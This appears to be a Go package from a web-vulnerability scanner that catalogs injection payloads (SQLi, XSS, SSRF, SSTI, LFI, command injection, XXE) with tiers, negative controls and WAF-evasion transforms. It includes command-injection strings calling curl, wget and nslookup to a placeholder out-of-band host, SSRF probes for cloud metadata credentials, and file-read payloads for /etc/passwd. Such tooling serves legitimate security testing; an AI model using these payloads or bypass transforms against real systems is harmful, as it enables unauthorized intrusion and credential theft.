// Package payload provides injection payload families, tiers, and WAF transforms.
// Payloads stay local — agents receive compact IDs/verdicts, not wordlist dumps.
package payload

import (
	"fmt"
	"net/url"
	"strings"
)

// Family of injection payloads.
type Family string

const (
	SQLi Family = "sqli"
	XSS  Family = "xss"
	SSRF Family = "ssrf"
	SSTI Family = "ssti"
	LFI  Family = "lfi"
	CMD  Family = "cmd"
	XXE  Family = "xxe"
)

// Tier controls aggressiveness (policy should gate escalate+).
type Tier string

const (
	TierProbe    Tier = "probe"
	TierConfirm  Tier = "confirm"
	TierEscalate Tier = "escalate"
)

// Payload is one closed experiment input.
type Payload struct {
	ID     string `json:"id"`
	Family Family `json:"family"`
	Tier   Tier   `json:"tier"`
	Value  string `json:"value"`
	// Control is a syntax-matched negative control for differential payloads.
	// Timing packs must compare Value against this zero-delay equivalent before
	// they may promote a signal. It is deliberately payload-specific, never
	// target- or program-specific.
	Control string   `json:"control,omitempty"`
	Tags    []string `json:"tags,omitempty"`
	Oracle  string   `json:"oracle,omitempty"` // suggested oracle
	// PairID links boolean true/false pairs (same id prefix).
	Pair string `json:"pair,omitempty"`
	// Expect is optional oracle hint (e.g. "49" for ssti math).
	Expect string `json:"expect,omitempty"`
}

// List returns built-in payloads for a family and optional tier filter.
func List(family Family, tier Tier) []Payload {
	all := catalog()
	var out []Payload
	for _, p := range all {
		if p.Family != family {
			continue
		}
		if tier != "" && p.Tier != tier {
			continue
		}
		out = append(out, p)
	}
	return out
}

// Families returns known family names.
func Families() []string {
	return []string{string(SQLi), string(XSS), string(SSRF), string(SSTI), string(LFI), string(CMD), string(XXE)}
}

// CompactList strips values for agent listing (IDs + meta only).
func CompactList(family Family, tier Tier) []map[string]any {
	ps := List(family, tier)
	out := make([]map[string]any, 0, len(ps))
	for _, p := range ps {
		out = append(out, map[string]any{
			"id": p.ID, "family": p.Family, "tier": p.Tier,
			"oracle": p.Oracle, "tags": p.Tags, "pair": p.Pair,
			"has_control": p.Control != "",
		})
	}
	return out
}

// Get returns a payload by ID.
func Get(id string) (Payload, bool) {
	for _, p := range catalog() {
		if p.ID == id {
			return p, true
		}
	}
	return Payload{}, false
}

// Render applies optional transforms to a payload value.
func Render(id string, transforms []string) (string, error) {
	p, ok := Get(id)
	if !ok {
		return "", fmt.Errorf("unknown payload %q", id)
	}
	return ApplyTransforms(p.Value, transforms), nil
}

// Canary builds a unique marker for reflection tests.
func Canary(seed string) string {
	if seed == "" {
		seed = "ares"
	}
	// alphanumeric-ish canary unlikely in normal pages
	return "aresCanary" + sanitize(seed) + "X7"
}

func sanitize(s string) string {
	var b strings.Builder
	for _, r := range s {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') {
			b.WriteRune(r)
		}
		if b.Len() > 12 {
			break
		}
	}
	if b.Len() == 0 {
		return "x"
	}
	return b.String()
}

func catalog() []Payload {
	var out []Payload
	out = append(out, sqliPayloads()...)
	out = append(out, xssPayloads()...)
	out = append(out, ssrfPayloads()...)
	out = append(out, sstiPayloads()...)
	out = append(out, lfiPayloads()...)
	out = append(out, cmdPayloads()...)
	out = append(out, xxePayloads()...)
	return out
}

func sqliPayloads() []Payload {
	return []Payload{
		// probe — error based
		{ID: "sqli.probe.quote", Family: SQLi, Tier: TierProbe, Value: "'", Tags: []string{"error"}, Oracle: "error"},
		{ID: "sqli.probe.dquote", Family: SQLi, Tier: TierProbe, Value: `"`, Tags: []string{"error"}, Oracle: "error"},
		{ID: "sqli.probe.tick", Family: SQLi, Tier: TierProbe, Value: "`", Tags: []string{"error"}, Oracle: "error"},
		{ID: "sqli.probe.paren", Family: SQLi, Tier: TierProbe, Value: "')", Tags: []string{"error"}, Oracle: "error"},
		{ID: "sqli.probe.or", Family: SQLi, Tier: TierProbe, Value: "' OR '1'='1", Tags: []string{"error", "logic"}, Oracle: "error"},
		{ID: "sqli.probe.and", Family: SQLi, Tier: TierProbe, Value: "' AND '1'='2", Tags: []string{"error", "logic"}, Oracle: "error"},
		// numeric boolean pairs
		{ID: "sqli.bool.true", Family: SQLi, Tier: TierConfirm, Value: "1 OR 1=1", Tags: []string{"boolean", "numeric"}, Oracle: "boolean", Pair: "sqli.bool"},
		{ID: "sqli.bool.false", Family: SQLi, Tier: TierConfirm, Value: "1 AND 1=2", Tags: []string{"boolean", "numeric"}, Oracle: "boolean", Pair: "sqli.bool"},
		{ID: "sqli.bool.trueq", Family: SQLi, Tier: TierConfirm, Value: "1' OR '1'='1", Tags: []string{"boolean"}, Oracle: "boolean", Pair: "sqli.boolq"},
		{ID: "sqli.bool.falseq", Family: SQLi, Tier: TierConfirm, Value: "1' AND '1'='2", Tags: []string{"boolean"}, Oracle: "boolean", Pair: "sqli.boolq"},
		// time — escalate (policy should limit)
		{ID: "sqli.time.mysql", Family: SQLi, Tier: TierEscalate, Value: "1' AND SLEEP(3)-- -", Control: "1' AND SLEEP(0)-- -", Tags: []string{"time", "mysql"}, Oracle: "time"},
		{ID: "sqli.time.mysql_num", Family: SQLi, Tier: TierEscalate, Value: "1 AND SLEEP(3)", Control: "1 AND SLEEP(0)", Tags: []string{"time", "mysql"}, Oracle: "time"},
		{ID: "sqli.time.pg", Family: SQLi, Tier: TierEscalate, Value: "1'; SELECT pg_sleep(3)--", Control: "1'; SELECT pg_sleep(0)--", Tags: []string{"time", "postgres"}, Oracle: "time"},
		{ID: "sqli.time.mssql", Family: SQLi, Tier: TierEscalate, Value: "1'; WAITFOR DELAY '0:0:3'--", Control: "1'; WAITFOR DELAY '0:0:0'--", Tags: []string{"time", "mssql"}, Oracle: "time"},
	}
}

func xssPayloads() []Payload {
	canary := "aresCanaryXSS7"
	return []Payload{
		{ID: "xss.probe.plain", Family: XSS, Tier: TierProbe, Value: canary, Tags: []string{"reflect"}, Oracle: "reflect", Expect: canary},
		{ID: "xss.probe.angle", Family: XSS, Tier: TierProbe, Value: "<" + canary + ">", Tags: []string{"reflect", "html"}, Oracle: "reflect", Expect: canary},
		{ID: "xss.confirm.script", Family: XSS, Tier: TierConfirm, Value: `"><script>/*` + canary + `*/</script>`, Tags: []string{"html"}, Oracle: "reflect_ctx", Expect: canary},
		{ID: "xss.confirm.img", Family: XSS, Tier: TierConfirm, Value: `"><img src=x onerror=/*` + canary + `*/>`, Tags: []string{"html", "event"}, Oracle: "reflect_ctx", Expect: canary},
		{ID: "xss.confirm.svg", Family: XSS, Tier: TierConfirm, Value: `" autofocus onfocus=/*` + canary + `*/a="`, Tags: []string{"attr"}, Oracle: "reflect_ctx", Expect: canary},
		{ID: "xss.confirm.js_str", Family: XSS, Tier: TierConfirm, Value: `';alert('` + canary + `')//`, Tags: []string{"js"}, Oracle: "reflect_ctx", Expect: canary},
		{ID: "xss.escalate.svg", Family: XSS, Tier: TierEscalate, Value: `<svg/onload=/*` + canary + `*/>`, Tags: []string{"html"}, Oracle: "reflect_ctx", Expect: canary},
	}
}

func ssrfPayloads() []Payload {
	// Placeholders: {{OOB}} replaced by pack with collaborator URL
	return []Payload{
		{ID: "ssrf.probe.oob_http", Family: SSRF, Tier: TierProbe, Value: "{{OOB}}", Tags: []string{"oob", "http"}, Oracle: "oob"},
		{ID: "ssrf.probe.oob_path", Family: SSRF, Tier: TierProbe, Value: "{{OOB}}/ssrf", Tags: []string{"oob"}, Oracle: "oob"},
		{ID: "ssrf.confirm.file", Family: SSRF, Tier: TierConfirm, Value: "file:///etc/passwd", Tags: []string{"file", "local"}, Oracle: "file_sig"},
		{ID: "ssrf.confirm.meta169", Family: SSRF, Tier: TierConfirm, Value: "http://169.254.169.254/latest/meta-data/", Tags: []string{"cloud", "metadata"}, Oracle: "metadata"},
		{ID: "ssrf.confirm.meta_aws", Family: SSRF, Tier: TierConfirm, Value: "http://169.254.169.254/latest/meta-data/iam/security-credentials/", Tags: []string{"cloud", "aws"}, Oracle: "metadata"},
		{ID: "ssrf.escalate.dict", Family: SSRF, Tier: TierEscalate, Value: "dict://{{OOB_HOST}}:80/", Tags: []string{"oob", "proto"}, Oracle: "oob"},
		{ID: "ssrf.escalate.gopher", Family: SSRF, Tier: TierEscalate, Value: "gopher://{{OOB_HOST}}:80/_ssrf", Tags: []string{"oob", "proto"}, Oracle: "oob"},
	}
}

func sstiPayloads() []Payload {
	return []Payload{
		{ID: "ssti.probe.jinja", Family: SSTI, Tier: TierProbe, Value: "{{7*7}}", Tags: []string{"jinja"}, Oracle: "eval", Expect: "49"},
		{ID: "ssti.probe.twig", Family: SSTI, Tier: TierProbe, Value: "{{7*'7'}}", Tags: []string{"twig"}, Oracle: "eval", Expect: "49"},
		{ID: "ssti.probe.freemarker", Family: SSTI, Tier: TierProbe, Value: "${7*7}", Tags: []string{"freemarker"}, Oracle: "eval", Expect: "49"},
		{ID: "ssti.probe.erb", Family: SSTI, Tier: TierProbe, Value: "<%= 7*7 %>", Tags: []string{"erb"}, Oracle: "eval", Expect: "49"},
		{ID: "ssti.probe.dot", Family: SSTI, Tier: TierProbe, Value: "#{7*7}", Tags: []string{"ruby"}, Oracle: "eval", Expect: "49"},
		{ID: "ssti.probe.smarty", Family: SSTI, Tier: TierProbe, Value: "{7*7}", Tags: []string{"smarty"}, Oracle: "eval", Expect: "49"},
		{ID: "ssti.confirm.jinja2", Family: SSTI, Tier: TierConfirm, Value: "{{7*7}}x{{7*7}}", Tags: []string{"jinja"}, Oracle: "eval", Expect: "49"},
	}
}

func lfiPayloads() []Payload {
	return []Payload{
		{ID: "lfi.probe.etc", Family: LFI, Tier: TierProbe, Value: "../../../etc/passwd", Tags: []string{"unix"}, Oracle: "file_sig"},
		{ID: "lfi.probe.etc_abs", Family: LFI, Tier: TierProbe, Value: "/etc/passwd", Tags: []string{"unix"}, Oracle: "file_sig"},
		{ID: "lfi.probe.win", Family: LFI, Tier: TierProbe, Value: "..\\..\\..\\windows\\win.ini", Tags: []string{"windows"}, Oracle: "file_sig"},
		{ID: "lfi.confirm.etc_null", Family: LFI, Tier: TierConfirm, Value: "../../../etc/passwd%00", Tags: []string{"unix", "null"}, Oracle: "file_sig"},
		{ID: "lfi.confirm.etc_enc", Family: LFI, Tier: TierConfirm, Value: "....//....//....//etc/passwd", Tags: []string{"unix", "bypass"}, Oracle: "file_sig"},
		{ID: "lfi.confirm.php_filter", Family: LFI, Tier: TierConfirm, Value: "php://filter/convert.base64-encode/resource=index.php", Tags: []string{"php", "wrapper"}, Oracle: "php_b64"},
		{ID: "lfi.escalate.proc", Family: LFI, Tier: TierEscalate, Value: "/proc/self/environ", Tags: []string{"linux"}, Oracle: "file_sig"},
	}
}

func cmdPayloads() []Payload {
	return []Payload{
		// Time-based blind (needs --allow-time)
		{ID: "cmd.probe.sleep_semi", Family: CMD, Tier: TierProbe, Value: "; sleep 3", Control: "; sleep 0", Tags: []string{"time", "unix"}, Oracle: "time"},
		{ID: "cmd.probe.sleep_pipe", Family: CMD, Tier: TierProbe, Value: "| sleep 3", Control: "| sleep 0", Tags: []string{"time", "unix"}, Oracle: "time"},
		{ID: "cmd.probe.sleep_and", Family: CMD, Tier: TierProbe, Value: "& sleep 3 &", Control: "& sleep 0 &", Tags: []string{"time", "unix"}, Oracle: "time"},
		{ID: "cmd.probe.tick_sleep", Family: CMD, Tier: TierProbe, Value: "`sleep 3`", Control: "`sleep 0`", Tags: []string{"time", "unix"}, Oracle: "time"},
		{ID: "cmd.probe.dollar_sleep", Family: CMD, Tier: TierProbe, Value: "$(sleep 3)", Control: "$(sleep 0)", Tags: []string{"time", "unix"}, Oracle: "time"},
		// OOB
		{ID: "cmd.confirm.curl_oob", Family: CMD, Tier: TierConfirm, Value: "; curl -s {{OOB}}/cmd #", Tags: []string{"oob", "unix"}, Oracle: "oob"},
		{ID: "cmd.confirm.wget_oob", Family: CMD, Tier: TierConfirm, Value: "; wget -q -O- {{OOB}}/cmd #", Tags: []string{"oob", "unix"}, Oracle: "oob"},
		{ID: "cmd.confirm.nslookup", Family: CMD, Tier: TierConfirm, Value: "; nslookup {{OOB_HOST}} #", Tags: []string{"oob", "dns"}, Oracle: "oob"},
		// Windows time
		{ID: "cmd.escalate.win_ping", Family: CMD, Tier: TierEscalate, Value: "& ping -n 4 127.0.0.1 &", Control: "& ping -n 1 127.0.0.1 &", Tags: []string{"time", "windows"}, Oracle: "time"},
	}
}

// XXE payloads are full XML bodies (used with Content-Type application/xml).
func xxePayloads() []Payload {
	return []Payload{
		{ID: "xxe.probe.file", Family: XXE, Tier: TierProbe,
			Value: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
			Tags:  []string{"file"}, Oracle: "file_sig"},
		{ID: "xxe.probe.oob", Family: XXE, Tier: TierProbe,
			Value: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "{{OOB}}/xxe">]><foo>&xxe;</foo>`,
			Tags:  []string{"oob"}, Oracle: "oob"},
		{ID: "xxe.confirm.param", Family: XXE, Tier: TierConfirm,
			Value: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{{OOB}}/xxe.dtd">%xxe;]><foo>bar</foo>`,
			Tags:  []string{"oob", "parameter"}, Oracle: "oob"},
		{ID: "xxe.confirm.expect", Family: XXE, Tier: TierConfirm,
			Value: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>`,
			Tags:  []string{"expect", "php"}, Oracle: "error"},
	}
}

// SubstituteOOB replaces OOB placeholders in a payload value.
func SubstituteOOB(value, oobURL, oobHost string) string {
	value = strings.ReplaceAll(value, "{{OOB}}", oobURL)
	value = strings.ReplaceAll(value, "{{OOB_HOST}}", oobHost)
	return value
}

// ApplyTransforms applies named transforms in order.
func ApplyTransforms(value string, transforms []string) string {
	out := value
	for _, t := range transforms {
		out = transformOne(out, strings.TrimSpace(strings.ToLower(t)))
	}
	return out
}

func transformOne(v, t string) string {
	switch t {
	case "", "none", "identity":
		return v
	case "url", "url_encode":
		return url.QueryEscape(v)
	case "double_url", "double_encode":
		return url.QueryEscape(url.QueryEscape(v))
	case "lower":
		return strings.ToLower(v)
	case "upper":
		return strings.ToUpper(v)
	case "mixed_case":
		return mixedCase(v)
	case "comment_slash", "sql_comment":
		return sqlCommentKeywords(v)
	case "whitespace_tab":
		return strings.ReplaceAll(v, " ", "\t")
	case "whitespace_nl":
		return strings.ReplaceAll(v, " ", "\n")
	case "plus_space":
		return strings.ReplaceAll(v, " ", "+")
	case "inline_comment":
		// insert /**/ between tokens roughly
		return strings.ReplaceAll(strings.ReplaceAll(v, " ", "/**/"), "'", "'/**/")
	case "unicode_slash":
		return strings.ReplaceAll(v, "/", "\u2215")
	case "html_entity":
		return htmlEntityLite(v)
	case "backslash_escape":
		return strings.ReplaceAll(v, "'", "\\'")
	case "double_write":
		return v + v
	case "null_byte":
		return v + "%00"
	case "path_dot":
		return "./" + v
	case "crlf_prefix":
		return "%0d%0a" + v
	default:
		return v
	}
}

func mixedCase(s string) string {
	var b strings.Builder
	upper := true
	for _, r := range s {
		if r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' {
			if upper {
				b.WriteString(strings.ToUpper(string(r)))
			} else {
				b.WriteString(strings.ToLower(string(r)))
			}
			upper = !upper
		} else {
			b.WriteRune(r)
		}
	}
	return b.String()
}

func sqlCommentKeywords(s string) string {
	// Soft keyword split for common SQL tokens
	repl := []struct{ a, b string }{
		{"UNION", "UN/**/ION"},
		{"union", "un/**/ion"},
		{"SELECT", "SEL/**/ECT"},
		{"select", "sel/**/ect"},
		{"SLEEP", "SL/**/EEP"},
		{"sleep", "sl/**/eep"},
		{"OR ", "O/**/R "},
		{"or ", "o/**/r "},
		{"AND ", "A/**/ND "},
		{"and ", "a/**/nd "},
	}
	out := s
	for _, r := range repl {
		out = strings.ReplaceAll(out, r.a, r.b)
	}
	return out
}

func htmlEntityLite(s string) string {
	var b strings.Builder
	for _, r := range s {
		switch r {
		case '<':
			b.WriteString("&lt;")
		case '>':
			b.WriteString("&gt;")
		case '"':
			b.WriteString("&quot;")
		case '\'':
			b.WriteString("&#39;")
		default:
			b.WriteRune(r)
		}
	}
	return b.String()
}
